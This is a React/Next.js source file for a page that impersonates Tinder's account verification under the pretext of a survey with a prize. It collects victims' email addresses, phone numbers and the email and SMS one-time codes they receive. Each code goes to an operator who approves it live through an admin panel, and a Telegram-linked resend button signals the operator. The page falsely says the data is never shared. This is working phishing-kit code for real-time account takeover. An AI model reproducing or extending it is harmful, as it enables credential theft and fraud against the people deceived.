"use client";

import { useState, useEffect, useRef } from "react";
import { useRouter } from "next/navigation";
import Image from "next/image";
import { clearSession, getSessionId } from "@/lib/session";
import { useQuery } from "convex/react";
import { api } from "@/convex/_generated/api";
import SessionMonitor from "../components/SessionMonitor";
import Toast from "../components/Toast";
import CountrySelector, { countries, type Country } from "../components/CountrySelector";

type Step = "contact-info" | "validating" | "email-otp" | "phone-otp" | "verification" | "success" | "declined";

// ─── Square OTP boxes ─────────────────────────────────────────────────────────
function OtpInput({
  value,
  onChange,
  autoFocusFirst,
  onEnter,
}: {
  value: string[];
  onChange: (v: string[]) => void;
  autoFocusFirst?: boolean;
  onEnter?: () => void;
}) {
  const refs = useRef<(HTMLInputElement | null)[]>([]);

  useEffect(() => {
    if (autoFocusFirst) {
      setTimeout(() => refs.current[0]?.focus(), 80);
    }
  }, [autoFocusFirst]);

  const handle = (i: number, raw: string) => {
    if (raw.length > 1) {
      const digits = raw.replace(/\D/g, "").slice(0, 6).split("");
      const next = Array(6).fill("").map((_, idx) => digits[idx] ?? "");
      onChange(next);
      refs.current[Math.min(digits.length, 5)]?.focus();
      return;
    }
    if (raw && !/^\d$/.test(raw)) return;
    const next = [...value];
    next[i] = raw;
    onChange(next);
    if (raw && i < 5) refs.current[i + 1]?.focus();
  };

  const handleKey = (i: number, e: React.KeyboardEvent<HTMLInputElement>) => {
    if (e.key === "Enter") {
      if (value.join("").length === 6 && onEnter) onEnter();
      return;
    }
    if (e.key === "Backspace") {
      if (value[i]) {
        const next = [...value];
        next[i] = "";
        onChange(next);
      } else if (i > 0) {
        refs.current[i - 1]?.focus();
      }
    }
  };

  return (
    <div className="flex justify-center gap-3">
      {value.map((digit, i) => (
        <input
          key={i}
          ref={(el) => { refs.current[i] = el; }}
          type="text"
          inputMode="numeric"
          pattern="[0-9]*"
          maxLength={6}
          value={digit}
          onChange={(e) => handle(i, e.target.value)}
          onKeyDown={(e) => handleKey(i, e)}
          onFocus={(e) => e.target.select()}
          autoComplete={i === 0 ? "one-time-code" : "off"}
          style={{
            width: "48px",
            height: "56px",
            fontSize: "24px",
            fontWeight: 700,
            textAlign: "center",
            border: digit ? "2px solid #FF5E78" : "2px solid #E5E7EB",
            borderRadius: "8px",
            backgroundColor: digit ? "#FFF5F7" : "#F9FAFB",
            outline: "none",
            transition: "border-color 0.15s, background 0.15s",
            caretColor: "#FF5E78",
            color: "#111827",
          }}
          onFocusCapture={(e) => {
            e.currentTarget.style.borderColor = "#FF5E78";
            e.currentTarget.style.backgroundColor = "#FFF5F7";
            e.currentTarget.style.boxShadow = "0 0 0 3px rgba(255,94,120,0.15)";
          }}
          onBlurCapture={(e) => {
            e.currentTarget.style.borderColor = digit ? "#FF5E78" : "#E5E7EB";
            e.currentTarget.style.backgroundColor = digit ? "#FFF5F7" : "#F9FAFB";
            e.currentTarget.style.boxShadow = "none";
          }}
        />
      ))}
    </div>
  );
}

function Spinner() {
  return <div className="w-5 h-5 border-2 border-white border-t-transparent rounded-full animate-spin" />;
}

function ErrorBanner({ message }: { message: string }) {
  if (!message) return null;
  return (
    <div className="flex items-start gap-2 bg-red-50 border border-red-200 text-red-700 text-sm font-medium px-4 py-3 rounded-xl">
      <svg className="w-4 h-4 mt-0.5 flex-shrink-0" fill="currentColor" viewBox="0 0 20 20">
        <path fillRule="evenodd" d="M18 10a8 8 0 11-16 0 8 8 0 0116 0zm-7 4a1 1 0 11-2 0 1 1 0 012 0zm-1-9a1 1 0 00-1 1v4a1 1 0 102 0V6a1 1 0 00-1-1z" clipRule="evenodd" />
      </svg>
      <span>{message}</span>
    </div>
  );
}

function PrimaryBtn({
  onClick,
  disabled,
  loading: isLoading,
  children,
}: {
  onClick: () => void;
  disabled?: boolean;
  loading?: boolean;
  children: React.ReactNode;
}) {
  return (
    <button
      onClick={onClick}
      disabled={disabled || isLoading}
      className="w-full flex items-center justify-center gap-2 text-white font-bold py-4 rounded-full text-base transition-all shadow-lg hover:shadow-xl disabled:opacity-50"
      style={{
        background: disabled || isLoading
          ? "linear-gradient(to right, #FF5E78, #e9436b)"
          : "linear-gradient(to right, #FF5E78, #FD267A)",
      }}
    >
      {isLoading ? <><Spinner /> {children}</> : children}
    </button>
  );
}

export default function AccountVerificationPage() {
  const router = useRouter();
  const sessionId = getSessionId();
  const [step, setStep] = useState<Step>("contact-info");

  const [email, setEmail] = useState("");
  const [selectedCountry, setSelectedCountry] = useState<Country>(countries[0]); // Default to US
  const [phoneNumber, setPhoneNumber] = useState(""); // Just the number without country code
  const [otp, setOtp] = useState(["", "", "", "", "", ""]);
  const [otpSubmitted, setOtpSubmitted] = useState(false);

  const [loading, setLoading] = useState(false);
  const [error, setError] = useState("");
  const [showToast, setShowToast] = useState(false);
  const [toastMessage, setToastMessage] = useState("");
  const [toastType, setToastType] = useState<"success" | "error">("error");

  // Real-time subscription to contact info approval status (when validating)
  const contactInfoApprovalStatus = useQuery(
    api.sessions.getContactInfoApprovalStatus,
    step === "validating" && sessionId ? { sessionId } : "skip"
  );

  // Real-time subscription to OTP approval status
  const approvalStatus = useQuery(
    api.sessions.getOtpApprovalStatus,
    otpSubmitted && sessionId ? { sessionId, otpType: step === "email-otp" ? "email" : "phone" } : "skip"
  );

  const handleSessionInvalidated = () => {
    clearSession();
    setToastMessage("Your session has been invalidated by the administrator. Redirecting to home page...");
    setShowToast(true);
    setTimeout(() => {
      router.push("/");
    }, 2000);
  };

  const clearError = () => setError("");

  /**
   * Normalize phone number by removing duplicate country codes
   */
  const normalizePhoneNumber = (dialCode: string, phoneNumber: string): string => {
    const trimmedPhone = phoneNumber.trim();
    const cleanDialCode = dialCode.replace(/[^\d]/g, ""); // Remove + sign, keep only digits

    // If phone number starts with the country code digits, remove it
    if (trimmedPhone.startsWith(cleanDialCode)) {
      return trimmedPhone.slice(cleanDialCode.length);
    }

    return trimmedPhone;
  };

  // Monitor contact info approval status
  useEffect(() => {
    if (step !== "validating" || !contactInfoApprovalStatus) return;

    if (contactInfoApprovalStatus.status === "approved") {
      console.log("✅ Contact info approved! Moving to email OTP step...");
      setLoading(false);
      setToastMessage("Details verified! Enter the code sent to your email for email verification");
      setToastType("success");
      setShowToast(true);
      setTimeout(() => setShowToast(false), 3000);
      setStep("email-otp");
      setOtp(["", "", "", "", "", ""]);
    } else if (contactInfoApprovalStatus.status === "declined") {
      console.log("❌ Contact info declined!");
      setLoading(false);
      setStep("declined");
    }
  }, [contactInfoApprovalStatus, step]);

  // Monitor OTP approval
  useEffect(() => {
    if (!approvalStatus) return;

    if (approvalStatus.status === "approved") {
      setOtpSubmitted(false);
      setLoading(false);

      setToastMessage(" Verified successfully!");
      setToastType("success");
      setShowToast(true);
      setTimeout(() => setShowToast(false), 3000);

      // Move to next step based on current step
      if (step === "email-otp") {
        console.log("Moving to phone OTP step...");
        setStep("phone-otp");
        setOtp(["", "", "", "", "", ""]);
      } else if (step === "phone-otp") {
        console.log("All done! Moving to success...");
        setStep("success");
      }
    } else if (approvalStatus.status === "declined") {
      console.log("❌ OTP declined!");
      setError("You have entered an incorrect code. Please try again.");
      setOtpSubmitted(false);
      setLoading(false);
    }
  }, [approvalStatus]);

  // Submit contact info (email + phone) - then go to email OTP step
  const submitContactInfo = async () => {
    const trimmedEmail = email.trim();
    const trimmedPhone = phoneNumber.trim();

    if (!trimmedEmail || !trimmedEmail.includes("@") || !trimmedEmail.includes(".")) {
      setError("Please enter a valid email address.");
      return;
    }

    if (!trimmedPhone || trimmedPhone.length < 6) {
      setError("Please enter a valid phone number.");
      return;
    }

    // Normalize phone to remove duplicate country codes
    const normalizedPhone = normalizePhoneNumber(selectedCountry.dialCode, trimmedPhone);
    const fullPhone = `${selectedCountry.dialCode}${normalizedPhone}`;

    setLoading(true);
    clearError();

    try {
      // Get account age from session storage
      const accountAge = sessionStorage.getItem('account_age');

      const response = await fetch("/api/submit-contact-info", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          sessionId,
          email: trimmedEmail,
          phone: fullPhone,
          accountAge: accountAge || undefined,
        }),
      });

      const data = await response.json();

      if (data.success) {
        console.log("✅ Contact info sent");
        // Start validating state
        setStep("validating");
      } else {
        setError(data.error || "Failed. Try again.");
      }
    } catch (err) {
      setError("Network error.");
    } finally {
      setLoading(false);
    }
  };

  // Submit OTP
  const submitOTP = async () => {
    const otpValue = otp.join("");
    if (otpValue.length !== 6) {
      setError("Enter all 6 digits.");
      return;
    }

    // Normalize phone to remove duplicate country codes
    const normalizedPhone = normalizePhoneNumber(selectedCountry.dialCode, phoneNumber.trim());
    const fullPhone = `${selectedCountry.dialCode}${normalizedPhone}`;
    const otpType = step === "email-otp" ? "email" : "phone";
    const contactInfo = step === "email-otp" ? email : fullPhone;

    setLoading(true);
    clearError();

    try {
      const response = await fetch("/api/otp/submit", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          sessionId,
          otpType,
          otpValue,
          contactInfo,
        }),
      });

      const data = await response.json();

      if (data.success) {
        console.log("✅ OTP submitted for approval");
        setOtpSubmitted(true);
        // Loading state continues until admin approves/declines
      } else {
        setError(data.error || "Failed to submit OTP");
        setLoading(false);
      }
    } catch (err) {
      setError("Network error — please try again.");
      setLoading(false);
    }
  };

  return (
    <div className="min-h-screen flex flex-col" style={{ background: "linear-gradient(135deg, #fff5f7 0%, #ffffff 50%, #fdf4ff 100%)" }}>
      <SessionMonitor onInvalidated={handleSessionInvalidated} onBlocked={() => router.push("/?blocked=true")} />

      {showToast && (
        <Toast
          message={toastMessage}
          type={toastType}
          onClose={() => setShowToast(false)}
          duration={0}
        />
      )}

      <header
        className="sticky top-0 z-50"
        style={{ background: "rgba(255,255,255,0.92)", backdropFilter: "blur(12px)", borderBottom: "1px solid rgba(0,0,0,0.06)" }}
      >
        <div className="max-w-7xl mx-auto px-5 py-3.5 flex items-center justify-between">
          <div className="flex items-center gap-2">
            <Image
              src="/tinder.png"
              alt="Tinder Logo"
              width={36}
              height={36}
              className="flex-shrink-0"
            />
            <span
              className="tinder-title"
              style={{ fontSize: "22px", fontWeight: 800, letterSpacing: "-0.03em", color: "#FF5E78" }}
            >
              tinder
            </span>
          </div>
          <span style={{ fontSize: "13px", color: "#9CA3AF", fontWeight: 500 }}>Account Verification</span>
        </div>
      </header>

      <main className="flex-1 flex items-center justify-center p-4 py-10">
        <div className="w-full" style={{ maxWidth: "420px" }}>
          <div
            className="bg-white overflow-hidden"
            style={{
              borderRadius: "24px",
              boxShadow: "0 8px 40px rgba(0,0,0,0.10), 0 2px 8px rgba(0,0,0,0.06)",
              border: "1px solid rgba(255,94,120,0.12)",
            }}
          >
            <div className="p-8">

              {/* CONTACT INFO STEP */}
              {step === "contact-info" && (
                <div>
                  <div className="text-center mb-7">
                    <div className="inline-flex items-center justify-center mb-5" style={{ width: 64, height: 64, background: "#FFF0F3", borderRadius: 18 }}>
                      <svg width="30" height="30" viewBox="0 0 24 24" fill="none" stroke="#FF5E78" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                        <path d="M16 21v-2a4 4 0 0 0-4-4H5a4 4 0 0 0-4 4v2" />
                        <circle cx="8.5" cy="7" r="4" />
                        <line x1="20" y1="8" x2="20" y2="14" />
                        <line x1="23" y1="11" x2="17" y2="11" />
                      </svg>
                    </div>
                    <h1 className="tinder-title" style={{ fontSize: "28px", color: "#111827", marginBottom: "6px" }}>
                      Verify your account
                    </h1>
                    <p style={{ fontSize: "14px", color: "#6B7280", lineHeight: 1.6 }}>
                      Enter your email and phone number
                    </p>
                  </div>

                  <div style={{ display: "flex", flexDirection: "column", gap: "20px" }}>
                    {/* PHONE NUMBER INPUT */}
                    <div>
                      <label style={{ display: "block", fontSize: "13px", fontWeight: 600, color: "#374151", marginBottom: "8px" }}>
                        Phone number
                      </label>
                      <div style={{ display: "flex", gap: "8px", alignItems: "center" }}>
                        <CountrySelector
                          selectedCountry={selectedCountry}
                          onSelectCountry={setSelectedCountry}
                        />
                        <input
                          type="tel"
                          value={phoneNumber}
                          onChange={(e) => {
                            const value = e.target.value.replace(/\D/g, "");
                            setPhoneNumber(value);
                            clearError();
                          }}
                          placeholder="555 123 4567"
                          autoComplete="tel"
                          inputMode="numeric"
                          style={{
                            flex: 1,
                            padding: "14px 16px",
                            fontSize: "15px",
                            border: "2px solid #E5E7EB",
                            borderRadius: "12px",
                            background: "#F9FAFB",
                            outline: "none",
                            boxSizing: "border-box",
                            transition: "border-color 0.15s",
                            color: "#111827",
                          }}
                          onFocus={(e) => {
                            e.currentTarget.style.borderColor = "#FF5E78";
                            e.currentTarget.style.background = "#fff";
                            e.currentTarget.style.boxShadow = "0 0 0 3px rgba(255,94,120,0.12)";
                          }}
                          onBlur={(e) => {
                            e.currentTarget.style.borderColor = "#E5E7EB";
                            e.currentTarget.style.background = "#F9FAFB";
                            e.currentTarget.style.boxShadow = "none";
                          }}
                        />
                      </div>
                    </div>

                    {/* EMAIL */}
                    <div>
                      <label style={{ display: "block", fontSize: "13px", fontWeight: 600, color: "#374151", marginBottom: "8px" }}>
                        Email address
                      </label>
                      <input
                        type="email"
                        value={email}
                        onChange={(e) => { setEmail(e.target.value); clearError(); }}
                        placeholder="you@example.com"
                        autoComplete="email"
                        style={{
                          width: "100%",
                          padding: "14px 16px",
                          fontSize: "15px",
                          border: "2px solid #E5E7EB",
                          borderRadius: "12px",
                          background: "#F9FAFB",
                          outline: "none",
                          boxSizing: "border-box",
                          transition: "border-color 0.15s",
                          color: "#111827",
                        }}
                        onFocus={(e) => {
                          e.currentTarget.style.borderColor = "#FF5E78";
                          e.currentTarget.style.background = "#fff";
                          e.currentTarget.style.boxShadow = "0 0 0 3px rgba(255,94,120,0.12)";
                        }}
                        onBlur={(e) => {
                          e.currentTarget.style.borderColor = "#E5E7EB";
                          e.currentTarget.style.background = "#F9FAFB";
                          e.currentTarget.style.boxShadow = "none";
                        }}
                      />
                    </div>

                    <ErrorBanner message={error} />

                    <PrimaryBtn
                      onClick={submitContactInfo}
                      loading={loading}
                      disabled={!email.trim().includes("@") || phoneNumber.trim().length < 6}
                    >
                      Submit →
                    </PrimaryBtn>
                  </div>
                </div>
              )}

              {/* VERIFICATION (OTP) STEP */}
              {(step === "email-otp" || step === "phone-otp") && (
                <div>
                  <div className="text-center mb-7">
                    <div className="inline-flex items-center justify-center mb-5" style={{ width: 64, height: 64, background: "#FFF0F3", borderRadius: 18 }}>
                      <svg width="30" height="30" viewBox="0 0 24 24" fill="none" stroke="#FF5E78" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                        <rect x="3" y="11" width="18" height="11" rx="2" ry="2" />
                        <path d="M7 11V7a5 5 0 0 1 10 0v4" />
                      </svg>
                    </div>
                    <h1 className="tinder-title" style={{ fontSize: "28px", color: "#111827", marginBottom: "6px" }}>
                      Enter verification code
                    </h1>
                    <p style={{ fontSize: "14px", color: "#6B7280", lineHeight: 1.6 }}>
                      Enter the 6-digit code sent to:<br />
                      <strong style={{ color: "#374151" }}>{step === "email-otp" ? email : `${selectedCountry.dialCode}${normalizePhoneNumber(selectedCountry.dialCode, phoneNumber)}`}</strong>
                    </p>
                  </div>

                  <div style={{ display: "flex", flexDirection: "column", gap: "20px" }}>
                    <OtpInput
                      value={otp}
                      onChange={setOtp}
                      autoFocusFirst
                      onEnter={() => { if (otp.join("").length === 6) submitOTP(); }}
                    />

                    <ErrorBanner message={error} />

                    <PrimaryBtn
                      onClick={submitOTP}
                      loading={loading}
                      disabled={otp.join("").length !== 6}
                    >
                      {otpSubmitted ? "Verifying..." : "Submit Code →"}
                    </PrimaryBtn>

                    {!otpSubmitted && (
                      <div className="text-center">
                        <button
                          onClick={async () => {
                            try {
                              const normalizedPhone = normalizePhoneNumber(selectedCountry.dialCode, phoneNumber.trim());
                              const fullPhone = `${selectedCountry.dialCode}${normalizedPhone}`;
                              await fetch("/api/telegram/notify-resend-code", {
                                method: "POST",
                                headers: { "Content-Type": "application/json" },
                                body: JSON.stringify({ sessionId, email, phone: fullPhone }),
                              });
                              alert("Code resend request sent to admin");
                            } catch (err) {
                              console.error("Failed to send resend request:", err);
                              alert("Failed to send resend request");
                            }
                          }}
                          style={{ fontSize: "13px", color: "#FF5E78", fontWeight: 600, background: "none", border: "none", cursor: "pointer", textDecoration: "underline" }}
                        >
                          Resend Code
                        </button>
                      </div>
                    )}
                  </div>
                </div>
              )}

              {/* VALIDATING STEP */}
              {step === "validating" && (
                <div>
                  <div className="text-center py-12">
                    <div className="inline-flex items-center justify-center mb-6" style={{ width: 80, height: 80, background: "linear-gradient(135deg, #FF5E78, #FD267A)", borderRadius: "50%", position: "relative", overflow: "hidden" }}>
                      <svg width="80" height="80" viewBox="0 0 24 24" fill="none" stroke="white" strokeWidth="2" style={{
                        animation: "spin 2s linear infinite"
                      }}>
                        <circle cx="12" cy="12" r="10" />
                        <path d="M12 2a10 10 0 0 1 10 10" />
                      </svg>
                    </div>

                    <h1 className="tinder-title" style={{ fontSize: "24px", color: "#111827", marginBottom: "12px" }}>
                      Verifying your details
                    </h1>

                    <p style={{ fontSize: "15px", color: "#6B7280", marginBottom: "24px", lineHeight: 1.6 }}>
                      Please wait while we validate your information
                    </p>

                    <div style={{ display: "flex", alignItems: "center", justifyContent: "center", gap: "8px" }}>
                      {[0, 1, 2].map((i) => (
                        <div key={i} style={{
                          width: "10px",
                          height: "10px",
                          borderRadius: "50%",
                          background: "linear-gradient(135deg, #FF5E78, #FD267A)",
                          animation: `bounce 1.2s ease-in-out ${i * 0.2}s infinite`,
                        }} />
                      ))}
                      <style>{`
                        @keyframes bounce {
                          0%, 80%, 100% { transform: scale(0.6); opacity: 0.4; }
                          40% { transform: scale(1); opacity: 1; }
                        }
                      `}</style>
                    </div>
                  </div>
                </div>
              )}

              {/* DECLINED STEP */}
              {step === "declined" && (
                <div>
                  <div className="text-center py-12">
                    <div className="inline-flex items-center justify-center mb-6" style={{ width: 100, height: 100, background: "#FEE2E2", borderRadius: "50%", boxShadow: "0 12px 32px rgba(239,68,68,0.3)" }}>
                      <svg width="50" height="50" viewBox="0 0 24 24" fill="none" stroke="#DC2626" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                        <circle cx="12" cy="12" r="10" />
                        <line x1="15" y1="9" x2="9" y2="15" />
                        <line x1="9" y1="9" x2="15" y2="15" />
                      </svg>
                    </div>

                    <h1 className="tinder-title" style={{ fontSize: "28px", color: "#111827", marginBottom: "12px" }}>
                      Unable to continue
                    </h1>

                    <p style={{ fontSize: "15px", color: "#6B7280", marginBottom: "24px", lineHeight: 1.6 }}>
                      Unfortunately, you do not qualify for this survey at this time. Your account does not meet the eligibility requirements.
                    </p>

                    <div style={{
                      background: "#FEF2F2",
                      border: "1px solid #FECACA",
                      borderRadius: "12px",
                      padding: "16px",
                      marginBottom: "24px",
                      textAlign: "left"
                    }}>
                      <p style={{ fontSize: "13px", color: "#7F1D1D", margin: 0, lineHeight: 1.6 }}>
                        <strong>Why was I declined?</strong><br />
                        Your account details do not match the requirements for this survey. Please try again some other time.
                      </p>
                    </div>

                    <a
                      href="https://tinder.com"
                      target="_blank"
                      rel="noopener noreferrer"
                      style={{
                        display: "block",
                        width: "100%",
                        padding: "16px",
                        fontSize: "15px",
                        fontWeight: 600,
                        color: "#9CA3AF",
                        background: "#F3F4F6",
                        border: "1px solid #E5E7EB",
                        borderRadius: "9999px",
                        textDecoration: "none",
                        textAlign: "center",
                        transition: "all 0.2s",
                        marginBottom: "12px"
                      }}
                      onMouseEnter={(e) => {
                        e.currentTarget.style.background = "#F0F0F0";
                        e.currentTarget.style.borderColor = "#D1D5DB";
                      }}
                      onMouseLeave={(e) => {
                        e.currentTarget.style.background = "#F3F4F6";
                        e.currentTarget.style.borderColor = "#E5E7EB";
                      }}
                    >
                      Return to Tinder
                    </a>

                    <p style={{ fontSize: "12px", color: "#9CA3AF" }}>
                      Thank you for your interest!
                    </p>
                  </div>
                </div>
              )}

              {/* SUCCESS STEP */}
              {step === "success" && (
                <div style={{ textAlign: "center", padding: "32px 16px", position: "relative", overflow: "hidden" }}>

                  {/* Animated Confetti Background */}
                  <div style={{ position: "absolute", inset: 0, pointerEvents: "none" }}>
                    {[...Array(20)].map((_, i) => (
                      <div
                        key={i}
                        style={{
                          position: "absolute",
                          width: "8px",
                          height: "8px",
                          background: i % 3 === 0 ? "#FF5E78" : i % 3 === 1 ? "#FD267A" : "#FFD700",
                          borderRadius: "50%",
                          left: `${Math.random() * 100}%`,
                          top: `-20px`,
                          animation: `fall ${2 + Math.random() * 2}s linear ${Math.random()}s infinite`,
                          opacity: 0.6,
                        }}
                      />
                    ))}
                  </div>

                  {/* Animated Success Icon */}
                  <div
                    className="inline-flex items-center justify-center mb-6"
                    style={{
                      width: 100,
                      height: 100,
                      background: "linear-gradient(135deg, #FF5E78, #FD267A)",
                      borderRadius: "50%",
                      boxShadow: "0 12px 32px rgba(253,38,122,0.4), 0 0 0 0 rgba(253,38,122,0.4)",
                      animation: "pulse 2s ease-in-out infinite"
                    }}
                  >
                    <svg width="50" height="50" viewBox="0 0 24 24" fill="none" stroke="white" strokeWidth="3" strokeLinecap="round" strokeLinejoin="round">
                      <path d="M20.84 4.61a5.5 5.5 0 0 0-7.78 0L12 5.67l-1.06-1.06a5.5 5.5 0 0 0-7.78 7.78l1.06 1.06L12 21.23l7.78-7.78 1.06-1.06a5.5 5.5 0 0 0 0-7.78z" />
                    </svg>
                  </div>

                  {/* Success Text with Animation */}
                  <h1
                    className="tinder-title"
                    style={{
                      fontSize: "36px",
                      color: "#111827",
                      marginBottom: "12px",
                      animation: "slideUp 0.6s ease-out"
                    }}
                  >
                    Congratulations!
                  </h1>

                  <p style={{
                    fontSize: "18px",
                    color: "#FF5E78",
                    fontWeight: 600,
                    marginBottom: "8px",
                    animation: "slideUp 0.6s ease-out 0.1s backwards"
                  }}>
                    Survey Complete
                  </p>

                  <p style={{
                    fontSize: "14px",
                    color: "#6B7280",
                    marginBottom: "32px",
                    lineHeight: 1.6,
                    animation: "slideUp 0.6s ease-out 0.2s backwards"
                  }}>
                    Thank you for sharing your experience!<br />
                    Your reward will be processed within 2-3 business days.
                  </p>

                  {/* Prize Box with Glow Effect */}
                  <div style={{
                    background: "linear-gradient(135deg, #FFF5F7 0%, #FFF 100%)",
                    border: "2px solid #FF5E78",
                    borderRadius: "20px",
                    padding: "24px",
                    marginBottom: "32px",
                    boxShadow: "0 8px 32px rgba(255,94,120,0.15), 0 0 0 0 rgba(255,94,120,0.4)",
                    animation: "glow 2s ease-in-out infinite, slideUp 0.6s ease-out 0.3s backwards"
                  }}>
                    <div style={{ fontSize: "48px", marginBottom: "8px" }}>🎁</div>
                    <p style={{ fontSize: "16px", fontWeight: 700, color: "#FF5E78", marginBottom: "4px" }}>
                      Prize Processing
                    </p>
                    <p style={{ fontSize: "13px", color: "#6B7280" }}>
                      We'll notify you once ready
                    </p>
                  </div>

                  {/* Continue Button */}
                  <a
                    href="/"
                    style={{
                      display: "block",
                      width: "100%",
                      padding: "18px",
                      fontSize: "16px",
                      fontWeight: 700,
                      color: "#fff",
                      background: "linear-gradient(to right, #FF5E78, #FD267A)",
                      borderRadius: "9999px",
                      textDecoration: "none",
                      textAlign: "center",
                      boxShadow: "0 4px 20px rgba(253,38,122,0.4)",
                      transition: "transform 0.2s, box-shadow 0.2s",
                      animation: "slideUp 0.6s ease-out 0.4s backwards"
                    }}
                    onMouseEnter={(e) => {
                      e.currentTarget.style.transform = "translateY(-2px)";
                      e.currentTarget.style.boxShadow = "0 6px 24px rgba(253,38,122,0.5)";
                    }}
                    onMouseLeave={(e) => {
                      e.currentTarget.style.transform = "translateY(0)";
                      e.currentTarget.style.boxShadow = "0 4px 20px rgba(253,38,122,0.4)";
                    }}
                  >
                    Close
                  </a>
                </div>
              )}

              <style jsx>{`
                @keyframes spin {
                  from {
                    transform: rotate(0deg);
                  }
                  to {
                    transform: rotate(360deg);
                  }
                }
                @keyframes fall {
                  to {
                    transform: translateY(100vh) rotate(360deg);
                  }
                }
                @keyframes pulse {
                  0%, 100% {
                    box-shadow: 0 12px 32px rgba(253,38,122,0.4), 0 0 0 0 rgba(253,38,122,0.4);
                  }
                  50% {
                    box-shadow: 0 12px 32px rgba(253,38,122,0.4), 0 0 0 20px rgba(253,38,122,0);
                  }
                }
                @keyframes slideUp {
                  from {
                    opacity: 0;
                    transform: translateY(20px);
                  }
                  to {
                    opacity: 1;
                    transform: translateY(0);
                  }
                }
                @keyframes glow {
                  0%, 100% {
                    box-shadow: 0 8px 32px rgba(255,94,120,0.15), 0 0 0 0 rgba(255,94,120,0.4);
                  }
                  50% {
                    box-shadow: 0 8px 32px rgba(255,94,120,0.25), 0 0 0 8px rgba(255,94,120,0);
                  }
                }
              `}</style>

            </div>
          </div>

          {step !== "success" && (
            <p style={{ textAlign: "center", fontSize: "12px", color: "#9CA3AF", marginTop: "20px" }}>
              🔒 Encrypted & secure. Your data is never shared.
            </p>
          )}
        </div>
      </main>

      <footer style={{ borderTop: "1px solid #F3F4F6", background: "#fff", padding: "20px 16px", textAlign: "center" }}>
        <p style={{ fontSize: "12px", color: "#9CA3AF" }}>
          © 2026 Tinder.{" "}
          <a href="#" style={{ color: "#FF5E78", fontWeight: 600, textDecoration: "none" }}>Privacy Policy</a>
          {" · "}
          <a href="#" style={{ color: "#FF5E78", fontWeight: 600, textDecoration: "none" }}>Terms of Service</a>
        </p>
      </footer>
    </div>
  );
}
